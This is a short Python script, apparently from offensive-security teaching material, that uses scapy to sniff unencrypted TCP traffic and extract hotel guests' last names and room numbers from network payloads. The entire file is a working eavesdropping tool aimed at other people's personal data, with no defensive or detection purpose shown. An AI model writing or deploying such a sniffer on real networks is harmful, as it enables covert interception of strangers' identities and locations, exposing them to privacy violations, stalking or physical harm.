import re
from scapy.all import conf, sniff
from scapy.packet import Packet

def findGuest(pkt: Packet) -> None:
    raw = pkt.sprintf("%Raw.load%")
    name = re.findall("(?i)LAST_NAME=(.*)&", raw)
    room = re.findall("(?i)ROOM_NUMBER=(.*)&", raw)
    if name:
        print(f"[+] Found Hotel Guest: {name[0]}, Room: {room[0]}")

def main() -> None:
    conf.iface = ""
    try:
        print("[*] Starting Hotel Guest Sniffer...")
        sniff(filter="tcp", prn=findGuest, store=0)
    except KeyboardInterrupt:
        exit(0)

if __name__ == "__main__":
    main()
